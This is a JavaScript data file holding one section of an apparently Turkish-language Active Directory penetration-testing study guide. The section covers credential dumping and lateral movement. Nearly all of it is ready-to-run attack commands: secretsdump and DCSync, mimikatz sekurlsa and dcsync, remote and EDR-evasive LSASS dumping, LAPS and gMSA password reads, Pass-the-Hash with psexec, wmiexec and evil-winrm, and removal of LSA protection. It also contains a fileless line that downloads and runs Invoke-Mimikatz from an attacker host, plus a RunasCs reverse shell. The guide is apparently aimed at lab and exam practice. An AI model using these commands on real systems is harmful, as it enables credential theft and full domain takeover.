/* Section 8 — Credential Dumping & Lateral Execution (stage: lateral) */
window.GW.push({
  id: "dumping",
  num: 8,
  navTitle: "Dumping & Lateral",
  title: "Credential Dumping & Lateral Execution",
  stage: "lateral",
  intro:
    "<p>Elinde <strong>admin yetkisi</strong> (local admin, DA, ya da DCSync hakkı) var ama hâlâ bir " +
    "kullanıcının parolasını/hash'ini çıkarman ve o kimlikle <b>başka makinelere sıçraman</b> gerekiyor. " +
    "Bu bölüm iki işi birleştirir: <b>(1) credential dumping</b> — SAM/LSA/LSASS/NTDS'ten sır çıkarma " +
    "(<code>secretsdump</code>, <code>mimikatz</code>, <code>lsassy</code>, LAPS, gMSA) ve " +
    "<b>(2) lateral execution</b> — bulduğun hash/parola ile uzak komut çalıştırma " +
    "(<code>psexec/wmiexec/evil-winrm</code> + Pass-the-Hash).</p>" +
    "<p>Altın kural: <b>plaintext parola → her yerde çalışır</b> (Kerberos + NTLM), <b>NT hash → PtH " +
    "(NTLM) ve Pass-the-Key (Kerberos)</b>, <b>DCSync → tüm domain hash'leri tek komutta</b>. " +
    "Bir hash bulduğunda önce <code>nxc smb <target-list> -u $USER -H &lt;nt&gt;</code> ile <b>nerede " +
    "admin olduğunu</b> tara (yeşil <code>Pwn3d!</code> = exec hazır).</p>",
  callouts: [
    { kind: "tip", text: "**Refleks:** Hash bulur bulmaz `nxc smb <hedef-listesi> -u $USER -H <nt>` ile spray et. `(Pwn3d!)` gördüğün her host'ta [[dumping]] exec method'ları çalışır. Yerel admin bir hash tüm domaine yayılmış olabilir (password reuse)." },
    { kind: "warn", text: "**Pass-the-Hash sınırı:** PtH sadece **NTLM** akışında çalışır. Modern kilitli domainlerde NTLM kapalıysa hash'i **Pass-the-Key / overpass-the-hash** ile Kerberos TGT'ye çevir ([[kerberos]]). Ayrıca sadece **NT** hash'i geçir — `LM:NT` formatında LM kısmı `aad3b435...` (boş) olmalı." },
    { kind: "warn", text: "**DCSync = etki alanı sonu ama gürültülü.** `-just-dc` NTDS'i replikasyon (DRSUAPI) ile çeker; EDR bunu yakalar. Sınavda serbest, gerçek angajmanda `-just-dc-user krbtgt` gibi hedefli çek. `krbtgt` hash'i → Golden Ticket ([[domainpriv]])." }
  ],
  tables: [
    {
      title: "Sır kaynağı → hangi araç / ne çıkar",
      headers: ["Kaynak", "İçinde ne var", "Araç", "Ön koşul"],
      rows: [
        ["**SAM + LSA**", "Yerel hesaplar (Administrator NT hash), LSA secrets, cached domain creds", "`secretsdump` / `lsadump::sam`", "Local admin (host)"],
        ["**LSASS**", "Oturum açmış kullanıcıların plaintext/NT hash + Kerberos tickets", "`mimikatz` / `lsassy` / `nanodump`", "SeDebug / local admin"],
        ["**NTDS.dit (DCSync)**", "**Tüm** domain hash'leri (krbtgt dahil)", "`secretsdump -just-dc`", "DCSync ACL / DA"],
        ["**LAPS**", "Yönetilen local admin parolası (plaintext, LDAP'ta)", "`nxc --laps` / `ldapsearch`", "ReadLAPSPassword ACL"],
        ["**gMSA**", "Servis hesabı yönetilen parolası (blob → NT hash)", "`gMSADumper` / `bloodyAD`", "ReadGMSAPassword ACL"],
        ["**DPAPI / cached**", "Kayıtlı tarayıcı/kimlik sırları, RDP creds", "`secretsdump` (cached), `mimikatz dpapi`", "Local admin"]
      ]
    }
  ],
  techniques: [
    {
      id: "secretsdump",
      title: "secretsdump.py — SAM/LSA + DCSync (uzaktan hash çıkarma)",
      term: "impacket secretsdump / DCSync",
      when: "🎯 Bir host'ta local admin oldun (`nxc ... (Pwn3d!)`) VEYA bir hesabın DCSync/Replication hakkı var (BloodHound: `GetChanges`+`GetChangesAll`). Amaç: parola girmeden hash toplamak.",
      prereq: "🧩 Local admin creds/hash (SAM+LSA için) ya da DC üzerinde DCSync yetkisi (`-just-dc` için). SMB/445 erişimi.",
      commands: [
        { label: "Linux", code: "# uzak host: SAM + LSA secrets + cached domain creds (local admin gerekir)\nsecretsdump.py $DOMAIN/$USER:$PASS@$IP\n# çıktı: Administrator:500:aad3b435...:<NThash>:::  +  [*] Dumping LSA Secrets  +  cached" },
        { label: "Linux", code: "# Pass-the-Hash ile (parola yok, sadece NT hash var)\nsecretsdump.py -hashes :$HASH $DOMAIN/$USER@$IP" },
        { label: "DCSync", code: "# DCSYNC: NTDS'ten TÜM domain hash'leri (DC'ye çalıştır, DA veya DCSync ACL)\nsecretsdump.py -just-dc $DOMAIN/$USER:$PASS@$DC_IP\n# sadece NT hash sütunu (Kerberoast/PtH için sade çıktı)\nsecretsdump.py -just-dc-ntlm $DOMAIN/$USER:$PASS@$DC_IP\n# hedefli: sadece krbtgt (Golden Ticket için) — gürültüyü azaltır\nsecretsdump.py -just-dc-user krbtgt $DOMAIN/$USER:$PASS@$DC_IP" },
        { label: "Linux", code: "# NTDS.dit + SYSTEM dosyalarını çevrimdışı elde ettiysen (VSS/backup)\nsecretsdump.py -ntds ntds.dit -system SYSTEM LOCAL" }
      ],
      output: "📤 `user:RID:LMhash:NThash:::` formatında hash listesi. `-just-dc` → domaindeki her hesap + `krbtgt` + `Administrator`. `[*] Dumping cached domain logon information` altında offline crack'lenebilir `$DCC2$` (hashcat mode 2100).",
      next: "🔗 NT hash'leri aldın → bu bölümdeki **Exec Methods (PtH)** ile lateral git; `krbtgt` hash'i → Golden Ticket [[domainpriv]]; roast'lanacak hesap gördüysen [[kerberos]].",
      stuck: "❌ `STATUS_ACCESS_DENIED` → local admin değilsin (sadece SAM/LSA için gerekir). `-just-dc` `DRSUAPI` hatası → hesabın DCSync yetkisi yok, IP olarak **DC** verdiğinden emin ol ($DC_IP). Clock skew → `sudo ntpdate $DC_IP`. Kerberos gerekirse `-k -no-pass` ekle.",
      boxes: ["Active", "Forest", "Blackfield", "Sauna", "Cascade", "Administrator"],
      deeper: "HackTricks → DCSync · Impacket wiki"
    },
    {
      id: "mimikatz",
      title: "mimikatz — LSASS'tan plaintext + hash + ticket (host içi)",
      term: "mimikatz sekurlsa / lsadump / dcsync",
      when: "🎯 Bir Windows host'ta interaktif/komut yürütme shell'in var (RDP, WinRM, psexec) ve o makinede oturum açmış **başka kullanıcıların** (özellikle admin/DA) parolalarını canlı bellekten çekmek istiyorsun.",
      prereq: "🧩 Host içinde local admin + `SeDebugPrivilege` (LSASS okumak için). AMSI/Defender genelde mimikatz.exe'yi yakalar → obfuscate/Invoke-Mimikatz/nanodump alternatifi. Cross-ref [[privesc]].",
      commands: [
        { label: "mimikatz", code: "# klasik akış: debug hakkı al, LSASS'tan tüm oturum sırlarını dök\nprivilege::debug\nsekurlsa::logonpasswords\n# çıktı: Username / NTLM / SHA1 / (bazen) plaintext Password" },
        { label: "mimikatz", code: "# yerel SAM hash'leri (local Administrator NT hash)\ntoken::elevate\nlsadump::sam\n# LSA secrets (servis hesabı parolaları, DPAPI anahtarları)\nlsadump::secrets" },
        { label: "mimikatz", code: "# DCSYNC (DC'ye gitmeden, domain hakkın varsa) — krbtgt hash'i çek\nlsadump::dcsync /domain:$DOMAIN /user:krbtgt\nlsadump::dcsync /domain:$DOMAIN /user:Administrator" },
        { label: "PowerShell", code: "# bellekten Invoke-Mimikatz (dosyasız, AMSI bypass gerekebilir)\nIEX (New-Object Net.WebClient).DownloadString('http://$LHOST/Invoke-Mimikatz.ps1')\nInvoke-Mimikatz -Command '\"privilege::debug\" \"sekurlsa::logonpasswords\"'" }
      ],
      output: "📤 `sekurlsa::logonpasswords` → her oturum için NTLM hash + varsa plaintext. `lsadump::dcsync /user:krbtgt` → `Hash NTLM: <krbtgt-hash>` (Golden Ticket malzemesi). `sekurlsa::tickets` → bellekteki Kerberos ticket'lar (PtT).",
      next: "🔗 DA/admin plaintext bulduysan doğrudan [[domainpriv]]; sadece NT hash → **Exec Methods (PtH)**; ticket bulduysan Pass-the-Ticket [[kerberos]]; krbtgt → Golden Ticket [[domainpriv]].",
      stuck: "❌ `ERROR kuhl_m_sekurlsa_acquireLSA` → SeDebug yok / PPL (LSA Protection) açık: `!+` ve `!processprotect /process:lsass.exe /remove` (mimidrv) ya da `nanodump`. Defender siliyorsa → dosyasız `Invoke-Mimikatz`, `nanodump`, ya da `comsvcs.dll` MiniDump. Credential Guard varsa plaintext yerine sadece hash çıkar.",
      boxes: ["Blackfield", "Sauna", "Cascade", "Monteverde", "Administrator"],
      deeper: "ired.team → Dumping LSASS · adsecurity.org → mimikatz"
    },
    {
      id: "lsassy-nanodump",
      title: "lsassy / nanodump — uzaktan & kaçınmalı LSASS dump",
      term: "lsassy / nanodump / comsvcs",
      term_alt: "remote LSASS",
      when: "🎯 mimikatz.exe host'a düşmüyor (AV) ya da interaktif shell yok. Uzaktan (SMB üzerinden) LSASS'ı dump edip hash'leri çekmek, ya da EDR'a takılmadan minimal footprint bırakmak istiyorsun.",
      prereq: "🧩 Hedefte local admin creds/hash (SMB 445). `lsassy` uzaktan çalışır; `nanodump` host içinde çalıştırılır (BOF/exe) ve Defender'a karşı LSASS handle'ı gizler.",
      commands: [
        { label: "lsassy", code: "# uzaktan LSASS dump + parse — tek komutta hash'ler\nlsassy -d $DOMAIN -u $USER -p $PASS $IP\n# PtH ile\nlsassy -d $DOMAIN -u $USER -H $HASH $IP" },
        { label: "nxc", code: "# netexec entegre lsassy modülü (birden çok host'a spray)\nnxc smb $IP -u $USER -p $PASS -M lsassy\n# nxc yerleşik dump metodları\nnxc smb $IP -u $USER -p $PASS --lsa\nnxc smb $IP -u $USER -p $PASS --sam" },
        { label: "Windows", code: "# LOLBIN: comsvcs.dll MiniDump (LSASS PID'ini bul, dosyaya dök)\ntasklist /fi \"imagename eq lsass.exe\"\nrundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump <LSASS_PID> C:\\Windows\\Temp\\lsass.dmp full" },
        { label: "nanodump", code: "# nanodump (EDR-kaçınmalı): handle spoofing + geçersiz imza\nnanodump.exe --write C:\\Windows\\Temp\\report.docx\n# offline parse (kali):\npypykatz lsa minidump lsass.dmp" }
      ],
      output: "📤 `lsassy` → doğrudan `user NThash` tablosu. `comsvcs`/`nanodump` → `.dmp` dosyası; `pypykatz lsa minidump lsass.dmp` ile offline parse → NTLM hash + plaintext. `nxc -M lsassy` çok host'ta hangi hesabın nerede oturumu var gösterir.",
      next: "🔗 Çıkan hash/plaintext → **Exec Methods (PtH)** ile lateral, ya da DA oturumu yakaladıysan [[domainpriv]].",
      stuck: "❌ `lsassy` `Unable to dump` → local admin değilsin ya da PPL açık (mimikatz gibi). comsvcs dump'ı Defender siler → `nanodump` veya dump'ı şifreli/uzak diske al. `pypykatz` parse edemezse dump eksik/yarım → tekrar dump al. WDigest kapalıysa plaintext gelmez, sadece hash — normal.",
      boxes: ["Blackfield", "Monteverde", "Cicada", "Administrator"],
      deeper: "HackTricks → Stealing Credentials · nanodump (fortra)"
    },
    {
      id: "laps",
      title: "LAPS — yönetilen local admin parolasını okuma",
      term: "ms-Mcs-AdmPwd read",
      when: "🎯 BloodHound sana bir hesabın bir bilgisayar objesi üzerinde **ReadLAPSPassword** (veya `All Extended Rights`) yetkisi olduğunu gösterdi. O makinenin local Administrator parolası LDAP'ta düz metin duruyor → oku ve gir.",
      prereq: "🧩 LAPS uzantısını okuyabilen bir hesabın creds'i. LDAP/389 erişimi. Legacy LAPS → `ms-Mcs-AdmPwd`; Windows LAPS → `msLAPS-Password` attribute.",
      commands: [
        { label: "nxc", code: "# netexec LAPS modülü — okuyabildiğin tüm bilgisayarların parolası\nnxc ldap $DC_IP -u $USER -p $PASS -M laps\n# SMB tarafından da (hedef makinede local admin girişini test eder)\nnxc smb $IP -u $USER -p $PASS --laps" },
        { label: "ldapsearch", code: "# legacy LAPS attribute'unu doğrudan LDAP'tan çek\nldapsearch -x -H ldap://$DC_IP -D \"$USER@$DOMAIN\" -w '$PASS' \\\n  -b \"dc=$(echo $DOMAIN | sed 's/\\./,dc=/g')\" \\\n  \"(ms-Mcs-AdmPwd=*)\" ms-Mcs-AdmPwd sAMAccountName" },
        { label: "Linux", code: "# pyLAPS ile (legacy + yeni LAPS)\npyLAPS.py --action get -d $DOMAIN -u $USER -p '$PASS' --dc-ip $DC_IP" },
        { label: "PowerShell", code: "# host içindeysen (RSAT/AdmPwd modülü)\nGet-AdmPwdPassword -ComputerName $DC_HOST\nGet-ADComputer <PC> -Properties ms-Mcs-AdmPwd | select ms-Mcs-AdmPwd" }
      ],
      output: "📤 `ms-Mcs-AdmPwd: <PlainTextPassword>` + hangi bilgisayara ait (`sAMAccountName`). Bu parola o host'un **local Administrator** parolasıdır.",
      next: "🔗 Parola ile → **Exec Methods** üzerinden `psexec/evil-winrm ...Administrator` ile o host'ta local admin shell al, sonra [[dumping]] mimikatz ile domain kullanıcı hash'leri topla.",
      stuck: "❌ `ms-Mcs-AdmPwd` boş/yok → o obje üzerinde okuma hakkın yok ya da LAPS o makinede aktif değil. Windows LAPS ise attribute `msLAPS-Password` (JSON) veya şifreli (`msLAPS-EncryptedPassword`) → çözmek için ek yetki gerek. Parola expire olduysa yeniden oku (rotasyon).",
      boxes: ["Timelapse", "Cicada", "Flight", "Support"],
      deeper: "HackTricks → LAPS · SpecterOps → Running LAPS"
    },
    {
      id: "gmsa",
      title: "gMSA — grup yönetilen servis hesabı parolasını dump",
      term: "msDS-ManagedPassword read",
      when: "🎯 BloodHound: bir hesabın bir gMSA (`svc_xxx$`) üzerinde **ReadGMSAPassword** yetkisi var. gMSA'nın managed password blob'unu okuyup NT hash'e çevirir, o servis hesabı olarak (çoğu zaman yüksek yetkili) devam edersin.",
      prereq: "🧩 gMSA'nın `msDS-ManagedPassword` attribute'unu okuyabilen bir principal'ın creds'i (PrincipalsAllowedToRetrieveManagedPassword üyesi). LDAP/389.",
      commands: [
        { label: "Linux", code: "# gMSADumper — blob'u çekip NTLM hash'ini hesaplar\ngMSADumper.py -u $USER -p '$PASS' -d $DOMAIN\n# çıktı: svc_account$:::<NThash>  (bu hash ile PtH / Kerberoast yapılır)" },
        { label: "nxc", code: "# netexec ile gMSA parolalarını listele\nnxc ldap $DC_IP -u $USER -p $PASS --gmsa\n# LDAPS gerektiğinde\nnxc ldap $DC_IP -u $USER -p $PASS --gmsa --gmsa-convert-id" },
        { label: "bloodyAD", code: "# bloodyAD ile managed password attribute'unu oku\nbloodyAD --host $DC_IP -d $DOMAIN -u $USER -p '$PASS' get object 'svc_gmsa$' --attr msDS-ManagedPassword" },
        { label: "PowerShell", code: "# host içindeysen (AD modülü) — blob'u alıp hash çıkar\n$m = (Get-ADServiceAccount -Identity 'svc_gmsa' -Properties msDS-ManagedPassword).'msDS-ManagedPassword'\n# ConvertFrom-ADManagedPasswordBlob (DSInternals) ile NT hash'e çevir" }
      ],
      output: "📤 `svc_gmsa$:::<NThash>` satırı (gMSADumper) veya `--gmsa` altında `Account: svc_xxx$  NTLM: <hash>`. Bu NT hash ile PtH/Pass-the-Key yapılır; hesabın SPN'i varsa ayrıca değerlidir.",
      next: "🔗 gMSA hash'i → **Exec Methods (PtH)** ile lateral; hesap DA/yüksek yetkili ise [[domainpriv]]; gMSA'nın delegation hakkı varsa [[delegation]].",
      stuck: "❌ `Reading msDS-ManagedPassword: no results` → o gMSA üzerinde okuma hakkın yok (yanlış principal). Attribute döner ama parse hatası → `--gmsa-convert-id` / DSInternals dene. LDAP değil LDAPS gerekiyorsa `nxc ldap ... --gmsa` port 636 kullan. Clock skew Kerberos'u bozar → senkron.",
      boxes: ["Cicada", "Intelligence", "Flight"],
      deeper: "HackTricks → Read gMSA password · SpecterOps"
    },
    {
      id: "exec-methods",
      title: "Exec Methods + Pass-the-Hash (uzaktan komut yürütme)",
      term: "psexec/wmiexec/winrm + PtH",
      when: "🎯 Geçerli creds VEYA NT hash'in var ve bir host'ta (`nxc ... (Pwn3d!)` doğruladı) uzaktan komut/shell çalıştırmak istiyorsun. Hangi metodu seçeceğin: iz/port/AV durumuna göre (aşağıdaki tabloya bak).",
      prereq: "🧩 Hedefte local admin olan bir hesabın parolası veya NT hash'i. Metoda göre port: psexec/smbexec→445, wmiexec→135+445, winrm→5985, rdp→3389.",
      commands: [
        { label: "impacket", code: "# psexec: SYSTEM shell (servis oluşturur — gürültülü, disk'e yazar)\npsexec.py $DOMAIN/$USER:$PASS@$IP\n# wmiexec: yarı-etkileşimli, servis kurmaz (daha sessiz)\nwmiexec.py $DOMAIN/$USER:$PASS@$IP\n# smbexec / atexec (zamanlanmış görev) alternatifleri\nsmbexec.py $DOMAIN/$USER:$PASS@$IP\natexec.py $DOMAIN/$USER:$PASS@$IP whoami" },
        { label: "PtH", code: "# PASS-THE-HASH: parola yerine NT hash geçir (LM boş: :NT)\npsexec.py -hashes :$HASH $DOMAIN/$USER@$IP\nwmiexec.py -hashes :$HASH $DOMAIN/$USER@$IP" },
        { label: "nxc", code: "# hangi host'ta admin? hash ile spray + komut çalıştır\nnxc smb $IP -u $USER -H $HASH -x 'whoami /all'\nnxc smb 10.10.10.0/24 -u $USER -H $HASH   # (Pwn3d!) taraması" },
        { label: "evil-winrm", code: "# WinRM (5985) shell — parola ya da PtH (-H sadece NT hash)\nevil-winrm -i $IP -u $USER -p '$PASS'\nevil-winrm -i $IP -u $USER -H $HASH" },
        { label: "xfreerdp", code: "# RDP ile Pass-the-Hash (Restricted Admin mode gerekir)\nxfreerdp /u:$USER /pth:$HASH /v:$IP /cert:ignore\n# plaintext RDP\nxfreerdp /u:$USER /p:'$PASS' /v:$IP /dynamic-resolution /cert:ignore" }
      ],
      output: "📤 psexec → `nt authority\\system` shell; wmiexec/evil-winrm → kullanıcı bağlamında shell; `nxc -x` → komut çıktısı satır içi. `(Pwn3d!)` = o host'ta admin exec doğrulandı.",
      next: "🔗 Shell aldın → o host'ta [[dumping]] (mimikatz/secretsdump) ile yeni hash topla, ya da yerel yetki eksikse [[privesc]]. Domain'de yayıl → yeni admin bulunca tekrar bu döngü.",
      stuck: "❌ `STATUS_LOGON_FAILURE` → creds/hash yanlış ya da hesap o host'ta admin değil. `STATUS_ACCESS_DENIED` ama giriş ok → local admin değilsin (UAC remote restriction: local hesapsa `LocalAccountTokenFilterPolicy`). WinRM `5985` kapalı → psexec/wmiexec'e geç. PtH modern DC'de NTLM kapalıysa → Pass-the-Key TGT [[kerberos]]. Kerberos zorunluysa `-k` + FQDN kullan (IP değil).",
      boxes: ["Active", "Forest", "Blackfield", "Cascade", "Administrator"],
      deeper: "HackTricks → Lateral Movement (PsExec/WMI/WinRM) · Impacket"
    },
    {
      id: "runas-token",
      title: "RunAs / Token — farklı kullanıcı bağlamına geçme",
      term: "runas /netonly · RunasCs",
      when: "🎯 Elinde bir kullanıcının **plaintext parolası** var ama bir shell/RDP oturumundasın ve komutları o kullanıcı kimliğiyle (ör. domain kaynaklarına erişmek için) çalıştırman gerekiyor. Ya da yakaladığın bir token'ı impersonate edeceksin.",
      prereq: "🧩 Host içinde komut yürütme. `runas /netonly` için hedef kullanıcının plaintext parolası; token impersonation için `SeImpersonate`/admin ([[privesc]]).",
      commands: [
        { label: "Windows", code: "# /netonly: creds sadece AĞ kaynaklarına gider (yerel doğrulama yapılmaz)\n# yeni cmd o kullanıcı bağlamında ağa çıkar — parolayı bilmen yeterli\nrunas /netonly /user:$DOMAIN\\$USER cmd.exe\n# açılan pencerede: klist / dir \\\\$DC_HOST\\SYSVOL ile doğrula" },
        { label: "RunasCs", code: "# RunasCs.exe: parola verilen kullanıcıyla non-interaktif komut (WinRM shell'e uygun)\nRunasCs.exe $USER '$PASS' cmd.exe -d $DOMAIN\n# reverse shell almak için\nRunasCs.exe $USER '$PASS' cmd.exe -d $DOMAIN -r $LHOST:4444" },
        { label: "PowerShell", code: "# PSCredential ile Invoke-Command / oturum (parola ile)\n$sec = ConvertTo-SecureString '$PASS' -AsPlainText -Force\n$cred = New-Object System.Management.Automation.PSCredential('$DOMAIN\\$USER',$sec)\nInvoke-Command -ComputerName $DC_HOST -Credential $cred -ScriptBlock { whoami }" },
        { label: "mimikatz", code: "# yakaladığın bir Kerberos ticket'ını mevcut oturuma enjekte et (PtT)\n# (token::elevate = mevcut process'te SYSTEM/admin token'ına yüksel)\ntoken::elevate\n# ya da ticket enjekte:  kerberos::ptt ticket.kirbi" }
      ],
      output: "📤 `runas /netonly` → yeni cmd penceresi; `klist` boştur ama `dir \\\\$DC_HOST\\SYSVOL` çalışır (ağ kimliği geçti). `RunasCs` → komut çıktısı / reverse shell o kullanıcı olarak. `Invoke-Command` → uzak host'ta o kimlikle sonuç.",
      next: "🔗 Yeni bağlamda ağ erişimin var → [[enum]]/[[acl]] ile o kullanıcının haklarını kullan, ya da doğrudan [[dumping]] exec methods ile hedef host'a git. Token impersonation ile SYSTEM aldıysan [[privesc]].",
      stuck: "❌ `runas /netonly` yerel oturumu değiştirmez (`whoami` hâlâ eski kullanıcı gösterir — normal, sadece **ağ** kimliği değişir; SYSVOL ile test et). RunasCs `Access Denied` → parola yanlış ya da `-l` logon type'ı uygun değil (`-l 9` = NewCredentials/netonly dene). Interaktif değilsen `runas` prompt bekler → `RunasCs` kullan.",
      boxes: ["Sauna", "Monteverde", "Timelapse", "Cascade"],
      deeper: "HackTricks → Impersonation · RunasCs (antonioCoco)"
    }
  ],
  tablesAfter: [
    {
      title: "Exec method seçimi — “hangi durumda hangisi”",
      headers: ["Metod", "Port", "İz / Gürültü", "Ne zaman seç"],
      rows: [
        ["`psexec.py`", "445", "**Yüksek** (servis + disk yazma)", "SYSTEM shell lazım, AV zayıf/lab"],
        ["`wmiexec.py`", "135+445", "Orta (servis yok)", "Daha sessiz, yarı-etkileşimli komut"],
        ["`smbexec.py`", "445", "Orta (geçici servis)", "psexec bloklu ama SMB açık"],
        ["`atexec.py`", "445", "Düşük-orta (task)", "Tek komut çalıştır, shell gerekmez"],
        ["`evil-winrm`", "5985/5986", "Düşük (meşru WinRM)", "5985 açık — en temiz interaktif shell"],
        ["`xfreerdp /pth`", "3389", "Görsel (GUI oturum)", "RDP açık + Restricted Admin, GUI iş"],
        ["`nxc -x`", "445", "Düşük (tek komut)", "Çok host'a spray + hızlı komut / `(Pwn3d!)` tara"]
      ]
    }
  ]
});
